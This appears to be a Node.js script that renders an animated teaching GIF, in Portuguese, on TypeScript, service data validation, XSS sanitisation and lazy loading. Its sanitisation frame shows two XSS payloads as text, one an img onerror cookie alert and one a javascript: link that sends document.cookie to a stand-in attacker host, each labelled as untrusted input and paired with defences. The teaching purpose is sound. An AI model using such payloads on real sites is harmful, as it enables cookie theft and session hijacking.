import fs from 'node:fs';
import path from 'node:path';
import { execFile, execFileSync } from 'node:child_process';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);

const ROOT = process.cwd();
const OUT_DIR = path.join(ROOT, 'public/assets/gifs');
const TMP_ROOT = '/tmp/flashconcursoti_ts_gif';
const W = 840;
const H = 460;

fs.mkdirSync(OUT_DIR, { recursive: true });
fs.rmSync(TMP_ROOT, { recursive: true, force: true });
fs.mkdirSync(TMP_ROOT, { recursive: true });

const SANS = 'Liberation-Sans';
const SANS_BOLD = 'Liberation-Sans-Bold';
const MONO = 'JetBrains-Mono-Regular';
const MONO_BOLD = 'JetBrains-Mono-Bold';

function esc(str) {
  return String(str).replace(/\\/g, '\\\\').replace(/'/g, "\\'");
}

class MvgCanvas {
  constructor() {
    this.cmds = ['text-antialias 1'];
  }

  rect(x, y, w, h, { fill = 'none', stroke = 'none', strokeWidth = 1, r = 0 } = {}) {
    this.cmds.push(`fill '${fill}'`);
    this.cmds.push(`stroke '${stroke}'`);
    this.cmds.push(`stroke-width ${strokeWidth}`);
    if (r > 0) {
      this.cmds.push(
        `roundrectangle ${x.toFixed(1)},${y.toFixed(1)} ${(x + w).toFixed(1)},${(y + h).toFixed(1)} ${r},${r}`
      );
    } else {
      this.cmds.push(
        `rectangle ${x.toFixed(1)},${y.toFixed(1)} ${(x + w).toFixed(1)},${(y + h).toFixed(1)}`
      );
    }
  }

  line(x1, y1, x2, y2, { stroke = '#94A3B8', strokeWidth = 2.5 } = {}) {
    this.cmds.push("fill 'none'");
    this.cmds.push(`stroke '${stroke}'`);
    this.cmds.push(`stroke-width ${strokeWidth}`);
    this.cmds.push(`line ${x1.toFixed(1)},${y1.toFixed(1)} ${x2.toFixed(1)},${y2.toFixed(1)}`);
  }

  arrow(x1, y1, x2, y2, { stroke = '#2563EB', strokeWidth = 3, head = 8 } = {}) {
    this.line(x1, y1, x2, y2, { stroke, strokeWidth });
    const angle = Math.atan2(y2 - y1, x2 - x1);
    const ax1 = x2 - head * Math.cos(angle - Math.PI / 6);
    const ay1 = y2 - head * Math.sin(angle - Math.PI / 6);
    const ax2 = x2 - head * Math.cos(angle + Math.PI / 6);
    const ay2 = y2 - head * Math.sin(angle + Math.PI / 6);
    this.cmds.push(`fill '${stroke}'`);
    this.cmds.push("stroke 'none'");
    this.cmds.push(
      `polygon ${x2.toFixed(1)},${y2.toFixed(1)} ${ax1.toFixed(1)},${ay1.toFixed(1)} ${ax2.toFixed(1)},${ay2.toFixed(1)}`
    );
  }

  text(x, y, str, { font = SANS, size = 14, fill = '#0F172A', align = 'left' } = {}) {
    this.cmds.push(`font '${font}'`);
    this.cmds.push(`font-size ${size}`);
    this.cmds.push(`fill '${fill}'`);
    this.cmds.push("stroke 'none'");
    if (align === 'center') {
      this.cmds.push('gravity North');
      const dx = x - W / 2;
      this.cmds.push(`text ${dx.toFixed(1)},${(y - size * 0.85).toFixed(1)} '${esc(str)}'`);
      this.cmds.push('gravity NorthWest');
    } else if (align === 'right') {
      this.cmds.push('gravity NorthEast');
      const dx = W - x;
      this.cmds.push(`text ${dx.toFixed(1)},${(y - size * 0.85).toFixed(1)} '${esc(str)}'`);
      this.cmds.push('gravity NorthWest');
    } else {
      this.cmds.push('gravity NorthWest');
      this.cmds.push(`text ${x.toFixed(1)},${(y - size * 0.85).toFixed(1)} '${esc(str)}'`);
    }
  }

  header(title, badgeText, badgeBg = '#2563EB') {
    this.rect(0, 0, W, H, { fill: '#F8FAFC' });
    this.rect(14, 14, W - 28, H - 28, { fill: '#FFFFFF', stroke: '#E2E8F0', strokeWidth: 2, r: 16 });
    this.rect(14, 14, W - 28, 56, { fill: '#1E3A8A', r: 16 });
    this.rect(14, 52, W - 28, 18, { fill: '#1E3A8A' });
    this.text(32, 49, title, { font: SANS_BOLD, size: 15.5, fill: '#FFFFFF' });
    const bw = Math.max(170, badgeText.length * 8.2 + 24);
    this.rect(W - 30 - bw, 27, bw, 30, { fill: badgeBg, stroke: '#93C5FD', strokeWidth: 1.2, r: 10 });
    this.text(W - 30 - bw / 2, 47, badgeText, { font: MONO_BOLD, size: 11, fill: '#FFFFFF', align: 'center' });
  }

  stageTabs(labels, activeIdx) {
    const startX = 32;
    const gap = 10;
    const totalW = W - 64;
    const tabW = (totalW - gap * (labels.length - 1)) / labels.length;
    labels.forEach((lbl, idx) => {
      const x = startX + idx * (tabW + gap);
      const isAct = idx === activeIdx;
      this.rect(x, 82, tabW, 28, {
        fill: isAct ? '#1E3A8A' : '#F1F5F9',
        stroke: isAct ? '#1E3A8A' : '#CBD5E1',
        strokeWidth: 1.4,
        r: 8,
      });
      this.text(x + tabW / 2, 100, lbl, {
        font: isAct ? SANS_BOLD : SANS,
        size: 11.2,
        fill: isAct ? '#FFFFFF' : '#475569',
        align: 'center',
      });
    });
  }

  footerBar(text, bg = '#EFF6FF', border = '#BFDBFE', color = '#1E3A8A') {
    this.rect(30, H - 66, W - 60, 38, { fill: bg, stroke: border, strokeWidth: 1.5, r: 10 });
    this.text(W / 2, H - 42, text, { font: SANS_BOLD, size: 12, fill: color, align: 'center' });
  }

  toString() {
    return this.cmds.join('\n');
  }
}

async function renderGif(name, totalFrames, fps, drawFrameFn) {
  const dir = path.join(TMP_ROOT, name);
  fs.mkdirSync(dir, { recursive: true });

  const jobs = [];
  for (let i = 0; i < totalFrames; i++) {
    const c = new MvgCanvas();
    drawFrameFn(c, i, totalFrames);
    const pngPath = path.join(dir, `f_${String(i).padStart(4, '0')}.png`);
    jobs.push({ mvg: c.toString(), pngPath });
  }

  const concurrency = 8;
  for (let i = 0; i < jobs.length; i += concurrency) {
    const batch = jobs.slice(i, i + concurrency);
    await Promise.all(
      batch.map(({ mvg, pngPath }) =>
        execFileAsync('convert', ['-size', `${W}x${H}`, 'xc:#F8FAFC', '-draw', mvg, pngPath])
      )
    );
  }

  const delay = Math.round(100 / fps);
  const outPath = path.join(OUT_DIR, `${name}.gif`);
  execFileSync('convert', [
    '-delay',
    String(delay),
    '-loop',
    '0',
    path.join(dir, 'f_*.png'),
    '-layers',
    'Optimize',
    outPath,
  ]);
  const stat = fs.statSync(outPath);
  console.log(`Generated ${name}.gif (${(stat.size / 1024).toFixed(1)} KB, ${totalFrames} frames @ ${fps}fps)`);
}

function drawTsFrame(c, i) {
  const stage = Math.floor(i / 12); // 0..3
  const local = i % 12;

  const badges = [
    ['1. TS VS JS', '#2563EB'],
    ['2. RETORNO SERVICE', '#059669'],
    ['3. SANITIZACAO XSS', '#DC2626'],
    ['4. LAZY LOAD & UX', '#7C3AED'],
  ];

  c.header('TypeScript na Pratica: Service, Sanitizacao e Lazy Load', badges[stage][0], badges[stage][1]);
  c.stageTabs(['1. TS vs JS', '2. Service & DTO', '3. Sanitizacao', '4. Lazy Load & UX'], stage);

  if (stage === 0) {
    // TS vs JS compilation & type erasure pipeline
    const active = Math.floor(local / 4); // 0, 1, 2
    c.rect(34, 128, 368, 240, {
      fill: active === 0 ? '#FFFBEB' : '#F8FAFC',
      stroke: active === 0 ? '#D97706' : '#CBD5E1',
      strokeWidth: active === 0 ? 2.5 : 1.5,
      r: 12,
    });
    c.text(52, 154, 'JavaScript (Tipagem Dinamica)', { font: SANS_BOLD, size: 14, fill: '#B45309' });
    c.rect(50, 168, 336, 98, { fill: '#0F172A', r: 8 });
    c.text(62, 190, 'function somar(a, b) {', { font: MONO, size: 12, fill: '#E2E8F0' });
    c.text(62, 212, '  return a + b;', { font: MONO, size: 12, fill: '#E2E8F0' });
    c.text(62, 234, '}', { font: MONO, size: 12, fill: '#E2E8F0' });
    c.text(62, 256, 'somar("10", 5); // "105" (bug silencioso!)', { font: MONO_BOLD, size: 11.5, fill: '#FCA5A5' });
    c.text(52, 294, '- Erro so aparece em tempo de execucao', { font: SANS, size: 12, fill: '#334155' });
    c.text(52, 316, '- Risco de TypeError: Cannot read of null', { font: SANS, size: 12, fill: '#334155' });
    c.text(52, 338, '- Executa direto no navegador / Node.js', { font: SANS, size: 12, fill: '#334155' });

    c.rect(438, 128, 368, 240, {
      fill: active >= 1 ? '#EFF6FF' : '#F8FAFC',
      stroke: active >= 1 ? '#2563EB' : '#CBD5E1',
      strokeWidth: active >= 1 ? 2.5 : 1.5,
      r: 12,
    });
    c.text(456, 154, 'TypeScript (Superset Estatico)', { font: SANS_BOLD, size: 14, fill: '#1D4ED8' });
    c.rect(454, 168, 336, 98, { fill: '#0F172A', r: 8 });
    c.text(466, 190, 'function somar(a: number, b: number): number', { font: MONO, size: 11.2, fill: '#93C5FD' });
    c.text(466, 212, '{ return a + b; }', { font: MONO, size: 12, fill: '#E2E8F0' });
    c.text(466, 234, 'somar("10", 5); // ERRO NO BUILD (tsc)!', { font: MONO_BOLD, size: 11.5, fill: '#34D399' });
    c.text(466, 256, '// Transpilado p/ JS (Type Erasure)', { font: MONO, size: 11.2, fill: '#FDE047' });
    c.text(456, 294, '- Contratos (interface/type) + strictNullChecks', { font: SANS, size: 12, fill: '#1E293B' });
    c.text(456, 316, '- unknown obriga validacao; any desliga checks', { font: SANS, size: 12, fill: '#1E293B' });
    c.text(456, 338, '- Tipos somem em runtime: valide APIs externas!', { font: SANS_BOLD, size: 12, fill: '#1D4ED8' });

    c.arrow(404, 248, 434, 248, { stroke: '#2563EB', strokeWidth: 3 });

    c.footerBar(
      'Regra de Ouro: TypeScript checa tipos no compile-time e transpila para JS puro (Type Erasure).',
      '#EFF6FF',
      '#BFDBFE',
      '#1E3A8A'
    );
  } else if (stage === 1) {
    // Service Return Pipeline: API JSON -> Type Guard/Zod -> Adapter/Mapper -> UI ViewModel
    const step = Math.floor(local / 3); // 0..3
    const boxes = [
      { x: 34, title: '1. API / JSON', sub: 'unknown (bruto)', code: 'valor: null\ndata: ISO', bg: '#F1F5F9', bd: '#64748B', col: '#334155' },
      { x: 230, title: '2. Type Guard', sub: 'Validacao Runtime', code: 'schema.safeParse\nstatus 401/404/500', bg: '#EFF6FF', bd: '#2563EB', col: '#1D4ED8' },
      { x: 426, title: '3. Mapper/DTO', sub: 'Normalizacao', code: '?. e ?? fallback\nIntl.NumberFormat', bg: '#ECFDF5', bd: '#059669', col: '#047857' },
      { x: 622, title: '4. ViewModel UI', sub: 'Exibicao Segura', code: 'status: success\n"R$ 149,90"', bg: '#FEF3C7', bd: '#D97706', col: '#B45309' },
    ];

    boxes.forEach((b, idx) => {
      const isAct = idx === step;
      c.rect(b.x, 134, 182, 132, {
        fill: b.bg,
        stroke: isAct ? '#0F172A' : b.bd,
        strokeWidth: isAct ? 3 : 1.6,
        r: 12,
      });
      c.text(b.x + 91, 160, b.title, { font: SANS_BOLD, size: 13, fill: b.col, align: 'center' });
      c.text(b.x + 91, 180, b.sub, { font: SANS, size: 11, fill: '#475569', align: 'center' });
      c.rect(b.x + 12, 194, 158, 56, { fill: '#0F172A', r: 7 });
      const lines = b.code.split('\n');
      c.text(b.x + 91, 217, lines[0], { font: MONO_BOLD, size: 11, fill: '#38BDF8', align: 'center' });
      c.text(b.x + 91, 238, lines[1], { font: MONO, size: 10.5, fill: '#E2E8F0', align: 'center' });
      if (idx < 3) {
        c.arrow(b.x + 184, 200, b.x + 195, 200, { stroke: isAct ? '#059669' : '#94A3B8', strokeWidth: 2.8 });
      }
    });

    c.rect(34, 286, 772, 86, { fill: '#0F172A', stroke: '#334155', strokeWidth: 1.5, r: 10 });
    c.text(52, 310, 'Discriminated Union para Estado da Tela:', { font: SANS_BOLD, size: 12.2, fill: '#FDE047' });
    c.text(
      52,
      334,
      'type AsyncState<T> = { status: "loading" } | { status: "error"; message: string } | { status: "success"; data: T };',
      { font: MONO, size: 10.6, fill: '#34D399' }
    );
    c.text(
      52,
      356,
      'Cancelamento: AbortController (fetch) ou switchMap (RxJS) evita respostas antigas sobrescreverem novas!',
      { font: SANS, size: 11.5, fill: '#CBD5E1' }
    );

    c.footerBar(
      'Nunca confie no JSON bruto da API: valide em runtime, trate erros HTTP e mapeie DTO -> ViewModel!',
      '#ECFDF5',
      '#A7F3D0',
      '#065F46'
    );
  } else if (stage === 2) {
    // Sanitization & XSS defense
    const phase = Math.floor(local / 4); // 0, 1, 2
    c.rect(34, 130, 772, 118, { fill: '#FEF2F2', stroke: '#EF4444', strokeWidth: 1.8, r: 12 });
    c.text(54, 155, 'Entrada Nao Confiavel (Payload de API / Formulario de Usuario):', {
      font: SANS_BOLD,
      size: 12.5,
      fill: '#991B1B',
    });
    c.rect(50, 168, 740, 64, { fill: '#0F172A', r: 8 });
    c.text(64, 192, 'bio: "<p>Ola!</p><img src=x onerror=alert(document.cookie)>"', {
      font: MONO_BOLD,
      size: 11.8,
      fill: '#FCA5A5',
    });
    c.text(64, 216, 'link: "javascript:fetch(\'https://atacante.site/?c=\'+document.cookie)"', {
      font: MONO_BOLD,
      size: 11.5,
      fill: '#FDBA74',
    });

    const shields = [
      {
        t: '1. Escape / Texto Puro',
        d: 'JSX {texto} / textContent\nEscape automatico de < > & "',
        bg: '#EFF6FF',
        bd: '#2563EB',
        col: '#1D4ED8',
      },
      {
        t: '2. Sanitizacao HTML',
        d: 'DOMPurify.sanitize(html)\nou Angular DomSanitizer',
        bg: '#ECFDF5',
        bd: '#059669',
        col: '#047857',
      },
      {
        t: '3. Validacao de URL',
        d: 'Allowlist https: / mailto:\nBloqueia javascript: e data:',
        bg: '#F5F3FF',
        bd: '#7C3AED',
        col: '#5B21B6',
      },
    ];
    shields.forEach((s, idx) => {
      const x = 34 + idx * 262;
      const isAct = idx === phase;
      c.rect(x, 266, 248, 108, {
        fill: s.bg,
        stroke: isAct ? '#0F172A' : s.bd,
        strokeWidth: isAct ? 2.8 : 1.6,
        r: 12,
      });
      c.text(x + 124, 294, s.t, { font: SANS_BOLD, size: 13, fill: s.col, align: 'center' });
      const lines = s.d.split('\n');
      c.text(x + 124, 324, lines[0], { font: MONO_BOLD, size: 11, fill: '#0F172A', align: 'center' });
      c.text(x + 124, 348, lines[1], { font: SANS, size: 11, fill: '#334155', align: 'center' });
    });

    c.footerBar(
      'Tipar como "string" NAO impede XSS! Sempre sanitize HTML dinamico e valide protocolos de URL.',
      '#FEF2F2',
      '#FECACA',
      '#991B1B'
    );
  } else {
    // Lazy Load & Friendly UX Features
    const active = Math.floor(local / 3); // 0..3
    const cards = [
      {
        x: 34,
        y: 130,
        t: 'Lazy Load & Code Splitting',
        c1: 'const Page = lazy(() => import("./Page"));',
        c2: 'Baixa o modulo so ao acessar -> LCP rapido!',
        bg: '#F5F3FF',
        bd: '#7C3AED',
        col: '#5B21B6',
      },
      {
        x: 430,
        y: 130,
        t: 'Skeleton & Empty States',
        c1: '<Suspense fallback={<CardSkeleton />}>',
        c2: 'Evita tela branca e Layout Shift (CLS).',
        bg: '#EFF6FF',
        bd: '#2563EB',
        col: '#1D4ED8',
      },
      {
        x: 34,
        y: 256,
        t: 'Debounce + AbortController',
        c1: 'Aguarda 300ms + cancela fetch anterior',
        c2: 'Busca fluida sem race condition nem flood.',
        bg: '#ECFDF5',
        bd: '#059669',
        col: '#047857',
      },
      {
        x: 430,
        y: 256,
        t: 'Error Boundary & Acessibilidade',
        c1: 'aria-live="polite" + fallback com Retry',
        c2: 'Erros isolados com recuperacao amigavel.',
        bg: '#FFFBEB',
        bd: '#D97706',
        col: '#B45309',
      },
    ];

    cards.forEach((cd, idx) => {
      const isAct = idx === active;
      c.rect(cd.x, cd.y, 376, 110, {
        fill: cd.bg,
        stroke: isAct ? '#0F172A' : cd.bd,
        strokeWidth: isAct ? 2.8 : 1.6,
        r: 12,
      });
      c.text(cd.x + 18, cd.y + 28, cd.t, { font: SANS_BOLD, size: 13.5, fill: cd.col });
      c.rect(cd.x + 16, cd.y + 42, 344, 30, { fill: '#0F172A', r: 6 });
      c.text(cd.x + 26, cd.y + 61, cd.c1, { font: MONO_BOLD, size: 10.6, fill: '#38BDF8' });
      c.text(cd.x + 18, cd.y + 92, cd.c2, { font: SANS, size: 11.5, fill: '#334155' });
    });

    c.footerBar(
      'UX Amigavel = Bundle leve (Lazy Load) + Skeleton sem CLS + Debounce/Cancelamento + Error Fallback!',
      '#F5F3FF',
      '#C4B5FD',
      '#5B21B6'
    );
  }
}

async function main() {
  await renderGif('typescript-service-sanitizacao-lazy-load', 48, 4, drawTsFrame);
  fs.rmSync(TMP_ROOT, { recursive: true, force: true });
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
